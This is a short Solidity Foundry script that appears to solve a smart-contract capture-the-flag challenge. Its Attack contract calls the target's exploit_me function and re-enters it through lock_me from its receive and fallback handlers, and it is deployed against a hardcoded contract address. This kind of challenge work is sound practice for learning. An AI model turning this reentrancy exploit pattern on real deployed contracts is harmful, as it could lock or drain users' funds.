// SPDX-License-Identifier: UNLICENSED

pragma solidity 0.8.13;
import {Script} from "forge-std/Script.sol";

interface IChallenge {
    function exploit_me(string memory _name) external;
    function lock_me() external;
}

contract Attack {
    IChallenge public target;

    constructor(address _target) {
        target = IChallenge(_target);
    }

    function attack(string calldata _name) external {
        target.exploit_me(_name);
    }

    function withdraw(address _address) external {
        payable(_address).transfer(address(this).balance);
    }

    receive() external payable {
        target.lock_me();
    }

    fallback() external payable {
        target.lock_me();
    }
}

contract ChallengeOneScript is Script {
    IChallenge public target;
    Attack public attacker;

    function run() public {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address player = vm.addr(privateKey);

        vm.startBroadcast(privateKey);
        attacker = new Attack(0x124EF8e3991dc49eeeC645C0349eAc792e01949a);
        attacker.attack("H4ck3d");


        vm.stopBroadcast();
    }
}
